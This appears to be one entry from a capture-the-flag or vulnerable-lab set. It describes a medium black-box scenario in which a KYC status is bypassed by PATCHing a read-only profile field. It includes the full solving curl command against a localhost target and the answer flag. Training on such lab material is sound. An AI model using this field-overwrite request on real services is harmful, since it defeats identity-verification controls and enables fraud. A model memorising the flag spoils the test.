# Scenario 158 — KYC bypass by editing read-only field via PATCH

**Port:** 8158 · **Difficulty:** medium · **Mode:** black-box · **Vuln:** BL-KYC

`curl -X PATCH -H content-type:application/json -d '{"kyc_status":"verified"}' http://localhost:8158/profile`.

## Flag
`FLAG{1f3dd0223d5c79bdd9fbdea55c41c88d}`
